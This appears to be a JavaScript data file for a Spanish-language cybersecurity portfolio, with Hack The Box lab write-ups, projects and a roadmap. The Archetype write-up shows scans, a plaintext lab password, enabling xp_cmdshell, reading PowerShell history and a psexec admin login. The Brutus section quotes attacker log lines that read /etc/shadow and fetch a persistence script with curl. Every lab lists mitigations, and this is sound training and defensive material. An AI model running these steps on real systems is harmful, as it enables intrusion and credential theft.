window.CYBER_NOTES = {
  profile: {
    alias: "lymax1337",
    github: "Kael-santoli",
    githubUrl: "https://github.com/Kael-santoli",
    writeupsRepo: "https://github.com/Kael-santoli/writype-HTB",
    youtubeVideo: "https://youtu.be/DE_W2fUHGEY",
    certName: "Cisco Networking Academy — Introduction to Cybersecurity",
    certImg: "assets/img/cisco-cyber.png",
  },
  labs: [
    {
      id: "archetype",
      name: "Archetype",
      platform: "Hack The Box · Starting Point",
      category: "red",
      os: "Windows",
      difficulty: "Very Easy",
      date: "2026-12-27",
      image: "assets/img/machine-archetype.jpg",
      summary: "Enumeración de recurso compartido SMB sin autenticación, extracción de credenciales en prod.dtsConfig, RCE mediante MSSQL xp_cmdshell y escalada a SYSTEM.",
      tags: ["SMB", "MSSQL", "xp_cmdshell", "Impacket", "PSReadLine"],
      repoUrl: "https://github.com/Kael-santoli/writype-HTB/tree/main/machines/starting-point/archetype",
      sections: [
        {
          id: "recon",
          title: "1. Reconocimiento y Enumeración",
          paragraphs: [
            "Escaneo inicial de puertos TCP abiertos con Nmap y enumeración de versiones sobre los servicios detectados."
          ],
          codeLang: "bash",
          code: "nmap -p- --open -sS --min-rate 5000 -n -Pn 10.129.x.x -oN nmap_all.txt\nnmap -sCV -p 135,139,445,1433 10.129.x.x -oN nmap_services.txt",
          bullets: [
            "135/tcp — Microsoft Windows RPC",
            "139, 445/tcp — SMB (Microsoft-DS)",
            "1433/tcp — Microsoft SQL Server (MSSQL)"
          ]
        },
        {
          id: "foothold",
          title: "2. Acceso Inicial (SMB + prod.dtsConfig + MSSQL)",
          paragraphs: [
            "Al listar los recursos compartidos SMB con sesión nula se encuentra el recurso backups accesible en lectura, que contiene el archivo de configuración SSIS prod.dtsConfig con credenciales de ARCHETYPE\\sql_svc en texto plano."
          ],
          codeLang: "xml",
          code: "<ConfiguredValue>\n  Data Source=.;Password=M3g4c0rp123;User ID=ARCHETYPE\\sql_svc;Initial Catalog=Catalog;Provider=SQLNCLI10.1;\n</ConfiguredValue>",
          bullets: [
            "Conexión al servicio MSSQL usando impacket/examples/mssqlclient.py con flag -windows-auth.",
            "Verificación de privilegios sysadmin y habilitación de xp_cmdshell para ejecutar comandos OS."
          ],
          code2Lang: "sql",
          code2: "SELECT is_srvrolemember('sysadmin');\nEXEC sp_configure 'show advanced options', 1; RECONFIGURE;\nEXEC sp_configure 'xp_cmdshell', 1; RECONFIGURE;\nEXEC xp_cmdshell 'whoami';"
        },
        {
          id: "privesc",
          title: "3. Escalada de Privilegios",
          paragraphs: [
            "Tras obtener reverse shell interactiva con nc64.exe como archetype\\sql_svc, la revisión del historial de PowerShell (PSReadLine) expone el uso previo de credenciales administrativas sobre el recurso backups."
          ],
          codeLang: "bash",
          code: "type C:\\Users\\sql_svc\\AppData\\Roaming\\Microsoft\\Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt\npython3 impacket/examples/psexec.py administrator@10.129.x.x"
        },
        {
          id: "mitigation",
          title: "4. Mitigación",
          bullets: [
            "Deshabilitar acceso anónimo en recursos compartidos SMB internos.",
            "No almacenar contraseñas en claro en archivos .dtsConfig ni mantener historiales con secretos en PSReadLine.",
            "Mantener desactivado xp_cmdshell y limitar privilegios de la cuenta de servicio MSSQL."
          ]
        }
      ]
    },
    {
      id: "brutus",
      name: "Brutus",
      platform: "Hack The Box · Sherlock (DFIR)",
      category: "blue",
      os: "Linux Forensics",
      difficulty: "Very Easy",
      date: "2026-12-15",
      image: "assets/img/machine-brutus.jpg",
      summary: "Análisis forense de intrusión SSH en servidor Ubuntu AWS: correlación entre auth.log y registros binarios wtmp mediante utmp.py, detección de backdoor y persistencia.",
      tags: ["DFIR", "auth.log", "wtmp", "utmp.py", "SSH"],
      repoUrl: "https://github.com/Kael-santoli/writype-HTB/tree/main/sherlocks/brutus",
      sections: [
        {
          id: "recon",
          title: "1. Parseo binario de wtmp con utmp.py",
          paragraphs: [
            "El archivo wtmp almacena en formato binario cada inicio de sesión, cierre y reinicio del sistema (ip-172-31-35-28, kernel 6.2.0-1017-aws). Usando scripts/utmp.py se convierte a línea temporal legible en CSV."
          ],
          codeLang: "bash",
          code: "python3 utmp.py wtmp | head -n 12",
          bullets: [
            "Sesiones administrativas legítimas observadas desde la IP 203.101.190.9 (usuarios ubuntu y root en pts/0).",
            "Correlación posterior con eventos de fuerza bruta y acceso exitoso en auth.log."
          ]
        },
        {
          id: "foothold",
          title: "2. Línea Temporal en auth.log",
          paragraphs: [
            "Filtrando inicios de sesión aceptados, creación de usuarios y ejecuciones sudo en auth.log se reconstruye la secuencia completa del atacante desde la IP 65.2.161.68:"
          ],
          codeLang: "text",
          code: "Mar  6 06:31:40 sshd[2411]: Accepted password for root from 65.2.161.68 port 34782 ssh2\nMar  6 06:34:18 useradd[2592]: new user: name=cyberjunkie, UID=1002, GID=1002, from=/dev/pts/1\nMar  6 06:35:15 usermod[2628]: add 'cyberjunkie' to group 'sudo'\nMar  6 06:37:34 sshd[2667]: Accepted password for cyberjunkie from 65.2.161.68 port 43260 ssh2\nMar  6 06:37:57 sudo: cyberjunkie : USER=root ; COMMAND=/usr/bin/cat /etc/shadow\nMar  6 06:39:38 sudo: cyberjunkie : USER=root ; COMMAND=/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh"
        },
        {
          id: "iocs",
          title: "3. Indicadores de Compromiso (IOCs)",
          bullets: [
            "IP atacante: 65.2.161.68 (vs IP legítima de administración 203.101.190.9).",
            "Usuario backdoor creado: cyberjunkie (UID 1002) añadido al grupo sudo.",
            "Lectura de /etc/shadow y descarga de herramienta de persistencia linper.sh vía curl."
          ]
        },
        {
          id: "mitigation",
          title: "4. Mitigación",
          bullets: [
            "Desactivar PermitRootLogin y PasswordAuthentication en sshd_config (solo llaves Ed25519).",
            "Implementar Fail2ban / rate-limiting en puerto 22 y alertas ante altas en useradd/usermod."
          ]
        }
      ]
    },
    {
      id: "cincodetiburon",
      name: "CincoDeTiburon",
      platform: "Hack The Box · Sherlock (Network DFIR)",
      category: "blue",
      os: "PCAPNG & Malware",
      difficulty: "Easy",
      date: "2026-12-18",
      image: "assets/img/machine-cincodetiburon.jpg",
      summary: "Forense de red sobre captura CincoDeTiburon.pcapng: extracción de ejecutable malicioso, decodificación XOR en Python (stash.bin) y parseo binario TLV de procesos.",
      tags: ["Wireshark", "tshark", "PCAPNG", "XOR", "Python"],
      repoUrl: "https://github.com/Kael-santoli/writype-HTB/tree/main/sherlocks/cincodetiburon",
      sections: [
        {
          id: "recon",
          title: "1. Análisis de Tráfico y Binario Extraído (Stream 30)",
          paragraphs: [
            "Dentro de CincoDeTiburon.pcapng se extrae RobRunAimBot_stream30.exe desde el flujo TCP 30. La inspección de strings revela llamadas a VirtualProtect (KERNEL32.dll), User-Agent Firefox/133.0, marcador PAYLOAD: e IP destino 10.0.0.6."
          ],
          codeLang: "text",
          code: "Host víctima: 10.0.0.34:50402  -->  C2 / Destino: 10.0.0.6:9876\nStream 37: Negociación TLS con indicador DOWNGRD · CN=mayert.kutch.bauch.io"
        },
        {
          id: "xor",
          title: "2. Decodificación XOR de stash.bin (xor.py)",
          paragraphs: [
            "Se escribió un script mínimo en Python aplicando la clave XOR repetitiva H3sN0tC0mingH0m3 sobre stash.bin, recuperando íntegramente el texto oculto y la contraseña del instalador:"
          ],
          codeLang: "python",
          code: "data = open(\"stash.bin\", \"rb\").read()\nkey = b\"H3sN0tC0mingH0m3\"\nout = bytes(data[i] ^ key[i % len(key)] for i in range(len(data)))\nprint(out.decode(\"utf-8\", \"replace\"))"
        },
        {
          id: "tlv",
          title: "3. Parseo TLV de Telemetría de Procesos (parse_procs.py)",
          paragraphs: [
            "Para decodificar los paquetes de telemetría con cabecera 0x03000000, parse_procs.py lee el PID en little-endian y recorre cada estructura tag-length-value (Proceso, Ruta, Comando, PPID, Usuario)."
          ],
          codeLang: "bash",
          code: "tshark -r CincoDeTiburon.pcapng -T fields -e frame.number -e data | python3 parse_procs.py"
        },
        {
          id: "mitigation",
          title: "4. Mitigación",
          bullets: [
            "Filtrado de tráfico saliente (egress filtering) hacia puertos no estándar como 9876/TCP.",
            "Control de aplicaciones (AppLocker / WDAC) frente a binarios no firmados descargados por el usuario."
          ]
        }
      ]
    }
  ],
  projects: [
    {
      id: "ws-superlab",
      name: "Wireshark SuperLab (ws_lab.py)",
      category: "BLUE TEAM / NETWORKING",
      image: "assets/img/kali-purple.jpg",
      summary: "Interfaz TUI en Python (Rich) que integra Kali WSL con Wireshark en Windows bajo perfil SuperLab_SOC y simulador de tráfico en vivo.",
      stack: ["Python", "Rich", "Wireshark", "PCAP", "WSL2"],
      code: "WIN_PROFILE = 'SuperLab_SOC'\nfrom live.traffic_sim import SCENARIOS\n# Lanza módulos de práctica y abre PCAPs en Wireshark.exe con perfil SOC",
      repo: null
    },
    {
      id: "kali-launcher",
      name: "Kali HTB Launcher (kali_htb.bat)",
      category: "PENTEST INFRASTRUCTURE",
      image: "assets/img/kali-red.jpg",
      summary: "Lanzador de un clic que valida el túnel OpenVPN HTB (US Machines 3, MTU 1120) y abre Kali Win-KeX a 1080p sin compresión JPEG en segundo monitor.",
      stack: ["Batch", "WSL2", "OpenVPN", "TigerVNC"],
      code: "wsl.exe -d kali-linux -- bash -lc \"kali-ready server-win labs\"\nstart \"\" \"win-kex-win-x64.exe\" -PreferredEncoding=Raw -FullScreen=1 localhost:1",
      repo: null
    },
    {
      id: "writype-htb",
      name: "writype-HTB & new_lab.sh",
      category: "DOCUMENTACIÓN / SECOPS",
      image: "assets/img/cicada-forensics.png",
      summary: "Repositorio de documentación HTB con .gitignore estricto anti-fugas (bloquea .ovpn, flags, hashes, pcapng, binarios) y CLI para crear nuevos writeups.",
      stack: ["Git", "Bash", "Markdown"],
      code: "./new_lab.sh machine nombre-maquina\n./new_lab.sh sherlock nombre-sherlock",
      repo: "https://github.com/Kael-santoli/writype-HTB"
    },
    {
      id: "tor-onion",
      name: "Tor Hidden Service Lab (.onion)",
      category: "PRIVACIDAD / REDES",
      image: "assets/img/brand-rune.png",
      summary: "Práctica controlada de publicación de servicios web aislados sobre red Tor (HiddenServiceDir / HiddenServicePort) sin exponer IP pública.",
      stack: ["Tor", "Linux Networking", "HTTP"],
      code: "# Servicio local aislado 127.0.0.1 -> descriptor .onion v3",
      repo: null
    },
    {
      id: "autosub-studio",
      name: "AutoSub Studio (GPU CUDA)",
      category: "AUTOMATIZACIÓN",
      image: "assets/img/brand-ly1337.png",
      summary: "Pipeline local en Python (faster-whisper CUDA + FFmpeg NVENC) con glosario técnico de Linux/Kali para generar subtítulos palabra por palabra en YouTube y Shorts.",
      stack: ["Python", "faster-whisper", "FFmpeg NVENC", "Tkinter"],
      code: "python pipeline.py \"clase_kali.mp4\" --mode youtube_1440p_vp9 --enhance-voice",
      repo: null
    }
  ],
  roadmap: [
    {
      phase: "Fase I — Fundamentos de Sistemas, Redes y Terminal",
      status: "COMPLETADO / ACTIVO",
      type: "done",
      items: [
        "Certificación Cisco Networking Academy: Introduction to Cybersecurity.",
        "Manejo fluido de terminal Linux: usuarios/permisos, redirección, procesos, bash scripting.",
        "Inspección de paquetes TCP/IP, DNS, ICMP y HTTP con Wireshark SuperLab.",
        "Entorno reproducible Kali WSL2 + OpenVPN HTB + Git/GitHub."
      ]
    },
    {
      phase: "Fase II — Práctica Dual Red Team & Blue Team (Actual)",
      status: "EN PROGRESO",
      type: "active",
      items: [
        "Resolución y documentación técnica de máquinas Hack The Box Starting Point y Easy.",
        "Investigación forense en HTB Sherlocks (logs SSH, análisis PCAPNG, parsers propios en Python).",
        "Divulgación semanal de comandos y prácticas de Kali Linux en YouTube y Shorts."
      ]
    },
    {
      phase: "Fase III — Especialización y Objetivos Profesionales",
      status: "PRÓXIMO HITO",
      type: "goal",
      items: [
        "Preparación hacia perfil Junior Pentester / SOC Analyst Tier 1 (ruta eJPT / CDSA / CPTS).",
        "Desarrollo de utilidades open-source en Python para triage forense y enumeración.",
        "Alcanzar +20 writeups públicos completos con análisis de causa raíz y remediación."
      ]
    }
  ]
};
